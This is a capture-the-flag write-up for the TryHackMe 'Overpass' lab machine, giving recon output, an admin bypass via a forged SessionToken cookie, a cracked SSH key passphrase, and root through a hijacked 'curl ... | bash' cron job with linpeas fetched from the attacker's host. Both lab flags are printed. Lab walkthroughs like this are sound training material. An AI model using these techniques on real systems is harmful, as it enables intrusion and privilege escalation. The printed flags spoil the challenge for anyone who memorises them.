# Overpass THM Writeup

nmap:

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % nmap -sCV 10.129.141.64
Starting Nmap 7.991 ( [https://nmap.org](https://nmap.org/) ) at 2026-10-16 15:30 +0100
Nmap scan report for 10.129.141.64
Host is up (0.040s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 ed:b9:ee:02:f2:8a:fc:72:52:d1:7f:27:1a:6f:78:e1 (RSA)
|   256 88:d2:41:63:30:c1:09:6f:f5:38:04:df:66:c4:51:e2 (ECDSA)
|_  256 08:56:20:3c:5f:37:ba:a2:ce:98:2f:23:77:1f:a9:4a (ED25519)
80/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
|_http-title: Overpass
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at [https://nmap.org/submit/](https://nmap.org/submit/) .
Nmap done: 1 IP address (1 host up) scanned in 21.19 seconds
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ %
```

gobuster dir -u [http://10.129.141.64](http://10.129.141.64) -w ~/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x php,txt,html

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % gobuster dir -u [http://10.129.141.64/](http://10.129.141.64/) -w ~/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url: [http://10.129.141.64/](http://10.129.141.64/)
[+] Method: GET
[+] Threads: 10
[+] Wordlist: /Users/raphaelybsk/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes: 404
[+] User Agent: gobuster/3.8.2
[+] Timeout: 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
# license, visit [http://creativecommons.org/licenses/by-sa/3.0/](http://creativecommons.org/licenses/by-sa/3.0/) (Status: 301) [Size: 0] [--> /%23%20license,%20visit%20http:/creativecommons.org/licenses/by-sa/3.0/]
img (Status: 301) [Size: 0] [--> img/]
downloads (Status: 301) [Size: 0] [--> downloads/]
aboutus (Status: 301) [Size: 0] [--> aboutus/]
admin (Status: 301) [Size: 42] [--> /admin/]
css (Status: 301) [Size: 0] [--> css/]
Progress: 220557 / 220557 (100.00%)
===============================================================
Finished
===============================================================
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ %
```

After looking for information on /admin page source, found the file login.js which contained this information about the login function:

```
if (statusOrCookie === "Incorrect credentials") {
        loginStatus.textContent = "Incorrect Credentials"
        passwordBox.value=""
    } else {
        Cookies.set("SessionToken",statusOrCookie)
        window.location = "/admin"
    }
```

With that, I assumed that it would be possible to login as an admin user if I changed the cookie SessionToken value:

```html
(base) raphaelybsk@Raphaels-MacBook-Air-3 Overpass % curl http://10.129.141.64/admin/ --cookie "SessionToken=blablabla"
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta http-equiv="X-UA-Compatible" content="IE=edge">
<title>Overpass</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<link rel="stylesheet" type="text/css" media="screen" href="/css/main.css">
<link rel="icon" type="image/png" href="/img/overpass.png" />
<script src="/main.js"></script>
</head>
<body>
<nav>
<img class="logo" src="/img/overpass.svg" alt="Overpass logo">
<h2 class="navTitle"><a href="/">Overpass</a></h2>
<a href="/aboutus">About Us</a>
<a href="/downloads">Downloads</a>
</nav>
<h1 class="pageHeading content">Welcome to the Overpass Administrator area</h1>
<h3 class="subtitle content">A secure password manager with support for Windows, Linux, MacOS and more</h3>
<div class="bodyFlexContainer content">
<div>
<p>Since you keep forgetting your password, James, I've set up SSH keys for you.</p>
<p>If you forget the password for this, crack it yourself. I'm tired of fixing stuff for you.

Also, we really need to talk about this "Military Grade" encryption. - Paradox</p>
<pre>-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,9F85D92F34F42626F13A7493AB48F337
LNu5wQBBz7pKZ3cc4TWlxIUuD/opJi1DVpPa06pwiHHhe8Zjw3/v+xnmtS3O+qiN
JHnLS8oUVR6Smosw4pqLGcP3AwKvrzDWtw2ycO7mNdNszwLp3uto7ENdTIbzvJal
73/eUN9kYF0ua9rZC6mwoI2iG6sdlNL4ZqsYY7rrvDxeCZJkgzQGzkB9wKgw1ljT
WDyy8qncljugOIf8QrHoo30Gv+dAMfipTSR43FGBZ/Hha4jDykUXP0PvuFyTbVdv
BMXmr3xuKkB6I6k/jLjqWcLrhPWS0qRJ718G/u8cqYX3oJmM0Oo3jgoXYXxewGSZ
AL5bLQFhZJNGoZ+N5nHOll1OBl1tmsUIRwYK7wT/9kvUiL3rhkBURhVIbj2qiHxR
3KwmS4Dm4AOtoPTIAmVyaKmCWopf6le1+wzZ/UprNCAgeGTlZKX/joruW7ZJuAUf
ABbRLLwFVPMgahrBp6vRfNECSxztbFmXPoVwvWRQ98Z+p8MiOoReb7Jfusy6GvZk
VfW2gpmkAr8yDQynUukoWexPeDHWiSlg1kRJKrQP7GCupvW/r/Yc1RmNTfzT5eeR
OkUOTMqmd3Lj07yELyavlBHrz5FJvzPM3rimRwEsl8GH111D4L5rAKVcusdFcg8P
9BQukWbzVZHbaQtAGVGy0FKJv1WhA+pjTLqwU+c15WF7ENb3Dm5qdUoSSlPzRjze
eaPG5O4U9Fq0ZaYPkMlyJCzRVp43De4KKkyO5FQ+xSxce3FW0b63+8REgYirOGcZ
4TBApY+uz34JXe8jElhrKV9xw/7zG2LokKMnljG2YFIApr99nZFVZs1XOFCCkcM8
GFheoT4yFwrXhU1fjQjW/cR0kbhOv7RfV5x7L36x3ZuCfBdlWkt/h2M5nowjcbYn
exxOuOdqdazTjrXOyRNyOtYF9WPLhLRHapBAkXzvNSOERB3TJca8ydbKsyasdCGy
AIPX52bioBlDhg8DmPApR1C1zRYwT1LEFKt7KKAaogbw3G5raSzB54MQpX6WL+wk
6p7/wOX6WMo1MlkF95M3C7dxPFEspLHfpBxf2qys9MqBsd0rLkXoYR6gpbGbAW58
dPm51MekHD+WeP8oTYGI4PVCS/WF+U90Gty0UmgyI9qfxMVIu1BcmJhzh8gdtT0i
n0Lz5pKY+rLxdUaAA9KVwFsdiXnXjHEE1UwnDqqrvgBuvX6Nux+hfgXi9Bsy68qT
8HiUKTEsukcv/IYHK1s+Uw/H5AWtJsFmWQs3bw+Y4iw+YLZomXA4E7yxPXyfWm4K
4FMg3ng0e4/7HRYJSaXLQOKeNwcf/LW5dipO7DmBjVLsC8eyJ8ujeutP/GcA5l6z
ylqilOgj4+yiS813kNTjCJOwKRsXg2jKbnRa8b7dSRz7aDZVLpJnEy9bhn6a7WtS
49TxToi53ZB14+ougkL4svJyYYIRuQjrUmierXAdmbYF9wimhmLfelrMcofOHRW2
+hL1kHlTtJZU8Zj2Y2Y3hd6yRNJcIgCDrmLbn9C5M0d7g0h2BlFaJIZOYDS6J6Yk
2cWk/Mln7+OhAApAvDBKVM7/LGR9/sVPceEos6HTfBXbmsiV+eoFzUtujtymv8U7
-----END RSA PRIVATE KEY-----</pre>
</div>
</div>
</body>
</html>%
```

It was also possible to get to this page by running the command `Cookies.set("SessionToken","anything")` on the browser console.

Then, I found a SSH Private Key:

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 Overpass % nano id_rsa
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,9F85D92F34F42626F13A7493AB48F337
LNu5wQBBz7pKZ3cc4TWlxIUuD/opJi1DVpPa06pwiHHhe8Zjw3/v+xnmtS3O+qiN
JHnLS8oUVR6Smosw4pqLGcP3AwKvrzDWtw2ycO7mNdNszwLp3uto7ENdTIbzvJal
73/eUN9kYF0ua9rZC6mwoI2iG6sdlNL4ZqsYY7rrvDxeCZJkgzQGzkB9wKgw1ljT
WDyy8qncljugOIf8QrHoo30Gv+dAMfipTSR43FGBZ/Hha4jDykUXP0PvuFyTbVdv
BMXmr3xuKkB6I6k/jLjqWcLrhPWS0qRJ718G/u8cqYX3oJmM0Oo3jgoXYXxewGSZ
AL5bLQFhZJNGoZ+N5nHOll1OBl1tmsUIRwYK7wT/9kvUiL3rhkBURhVIbj2qiHxR
3KwmS4Dm4AOtoPTIAmVyaKmCWopf6le1+wzZ/UprNCAgeGTlZKX/joruW7ZJuAUf
ABbRLLwFVPMgahrBp6vRfNECSxztbFmXPoVwvWRQ98Z+p8MiOoReb7Jfusy6GvZk
VfW2gpmkAr8yDQynUukoWexPeDHWiSlg1kRJKrQP7GCupvW/r/Yc1RmNTfzT5eeR
OkUOTMqmd3Lj07yELyavlBHrz5FJvzPM3rimRwEsl8GH111D4L5rAKVcusdFcg8P
9BQukWbzVZHbaQtAGVGy0FKJv1WhA+pjTLqwU+c15WF7ENb3Dm5qdUoSSlPzRjze
eaPG5O4U9Fq0ZaYPkMlyJCzRVp43De4KKkyO5FQ+xSxce3FW0b63+8REgYirOGcZ
4TBApY+uz34JXe8jElhrKV9xw/7zG2LokKMnljG2YFIApr99nZFVZs1XOFCCkcM8
GFheoT4yFwrXhU1fjQjW/cR0kbhOv7RfV5x7L36x3ZuCfBdlWkt/h2M5nowjcbYn
exxOuOdqdazTjrXOyRNyOtYF9WPLhLRHapBAkXzvNSOERB3TJca8ydbKsyasdCGy
AIPX52bioBlDhg8DmPApR1C1zRYwT1LEFKt7KKAaogbw3G5raSzB54MQpX6WL+wk
6p7/wOX6WMo1MlkF95M3C7dxPFEspLHfpBxf2qys9MqBsd0rLkXoYR6gpbGbAW58
dPm51MekHD+WeP8oTYGI4PVCS/WF+U90Gty0UmgyI9qfxMVIu1BcmJhzh8gdtT0i
n0Lz5pKY+rLxdUaAA9KVwFsdiXnXjHEE1UwnDqqrvgBuvX6Nux+hfgXi9Bsy68qT
8HiUKTEsukcv/IYHK1s+Uw/H5AWtJsFmWQs3bw+Y4iw+YLZomXA4E7yxPXyfWm4K
4FMg3ng0e4/7HRYJSaXLQOKeNwcf/LW5dipO7DmBjVLsC8eyJ8ujeutP/GcA5l6z
ylqilOgj4+yiS813kNTjCJOwKRsXg2jKbnRa8b7dSRz7aDZVLpJnEy9bhn6a7WtS
49TxToi53ZB14+ougkL4svJyYYIRuQjrUmierXAdmbYF9wimhmLfelrMcofOHRW2
+hL1kHlTtJZU8Zj2Y2Y3hd6yRNJcIgCDrmLbn9C5M0d7g0h2BlFaJIZOYDS6J6Yk
2cWk/Mln7+OhAApAvDBKVM7/LGR9/sVPceEos6HTfBXbmsiV+eoFzUtujtymv8U7
-----END RSA PRIVATE KEY-----
```

and tried to use it to gain access to James’s ssh:

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 Overpass % ssh -i id_rsa [james@10.129.141.64](mailto:james@10.129.141.64)
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See [https://openssh.com/pq.html](https://openssh.com/pq.html)
Enter passphrase for key 'id_rsa':
```

but a passphrase was needed, which I decrypted using john:

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 Overpass % ~/ssh2john.py id_rsa > output.hash
(base) raphaelybsk@Raphaels-MacBook-Air-3 Overpass % john output.hash --wordlist=~/SecLists/Passwords/Leaked-Databases/rockyou.txt
Warning: detected hash type "SSH", but the string is also recognized as "ssh-opencl"
Use the "--format=ssh-opencl" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Note: This format may emit false positives, so it will keep trying even after
finding a possible candidate.
Press 'q' or Ctrl-C to abort, almost any other key for status
james13          (/Users/raphaelybsk/Overpass/id_rsa)
1g 0:00:00:06 DONE (2026-10-16 16:38) 0.1589g/s 2280Kp/s 2280Kc/s 2280KC/s *7¡Vamos!
Session completed
```

james13 
Giving me access to James’s through SSH:

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 Overpass % ssh -i id_rsa james@10.129.141.64
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'id_rsa':
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.15.0-139-generic x86_64)

- Documentation: https://help.ubuntu.com/
- Management: https://landscape.canonical.com
- Support: https://ubuntu.com/pro

System information as of Fri Oct 16 15:50:43 UTC 2026

System load:  0.09               Processes:             102
Usage of /:   30.7% of 18.53GB   Users logged in:       0
Memory usage: 18%                IPv4 address for eth0: 10.129.141.64
Swap usage:   0%

Expanded Security Maintenance for Infrastructure is not enabled.

0 updates can be applied immediately.

58 additional security updates are available with ESM Infra.
Learn more about enabling ESM Infra service for Ubuntu 20.04 at https://ubuntu.com/20-04

Your Hardware Enablement Stack (HWE) is supported until April 2025.

Last login: Sat Jun 27 04:45:40 2020 from 192.168.170.1
james@ip-10-129-141-64:~$ cat user.txt
thm{65c1aaf000506e56996822c6281e6bf7}
```

```bash
james@ip-10-129-141-64:~ls -la
total 52
drwxr-xr-x 6 james james 4096 Oct 16 16:29 .
drwxr-xr-x 5 root  root  4096 Oct 16 14:19 ..
lrwxrwxrwx 1 james james    9 Jun 27  2020 .bash_history -> /dev/null
-rw-r--r-- 1 james james  220 Jun 27  2020 .bash_logout
-rw-r--r-- 1 james james 3771 Jun 27  2020 .bashrc
drwx------ 2 james james 4096 Jun 27  2020 .cache
drwx------ 3 james james 4096 Oct 16 16:04 .gnupg
drwxrwxr-x 3 james james 4096 Jun 27  2020 .local
-rw-r--r-- 1 james james   49 Jun 27  2020 .overpass
-rw-r--r-- 1 james james  807 Jun 27  2020 .profile
-rw------- 1 james james   17 Oct 16 16:29 .python_history
drwx------ 2 james james 4096 Jun 27  2020 .ssh
-rw-rw-r-- 1 james james  438 Jun 27  2020 todo.txt
-rw-rw-r-- 1 james james   38 Jun 27  2020 user.txt
james@ip-10-129-141-64:~ cat .bash_history
james@ip-10-129-141-64:~$ cat todo.txt
To Do:
Update Overpass' Encryption, Muirland has been complaining that it's not strong enough
Write down my password somewhere on a sticky note so that I don't forget it.
Wait, we make a password manager. Why don't I just use that?
Test Overpass for macOS, it builds fine but I'm not sure it actually works
Ask Paradox how he got the automated build script working and where the builds go.
They're not updating on the website
james@ip-10-129-141-64:~$ cat .overpass
,LQ?2>6QiQ$JDE6>Q[QA2DDQiQD2J5C2H?=J:?8A:4EFC6QN.
james@ip-10-129-141-64:~$
```

Also found this ROT-47 encrypted file:

[{"name":"System","pass":"saydrawnlyingpicture"}]

Transferred linpeas to run it on James’s machine to try to escalate privileges.

Local machine:                                                                       `python3 -m http.server 8000`

James’s machine:                                                                         `wget http://192.168.132.179:8000/linpeas.sh`

With linpeas, found out that the command:                                     `root curl overpass.thm/downloads/src/buildscript.sh | bash` was running from minute to minute.                                          Also found that the file /etc/hosts/ could be edited by me.

```bash
127.0.0.1 localhost
127.0.1.1 overpass-prod
192.168.132.179 overpass.thm # changed the original IP to my local machine IP, so the curl command would run on my local machine
```

After that, I created the /downloads/src/buildscript.sh path and file, with the content:

```bash
#!/bin/bash
chmod +s /bin/bash
```

Then I opened an http server on my local machine for it to be able to get the request from the victim’s machine:             `python3 -m http.server 80` 

Finally, I just waited for 1 minute for the command to be executed, giving /bin/bash SUID permission.

```bash
james@ip-10-129-141-64:/$ /bin/bash -p
bash-5.0# cat /root/root.txt
thm{7f336f8c359dbac18d54fdd64ea753bb}
```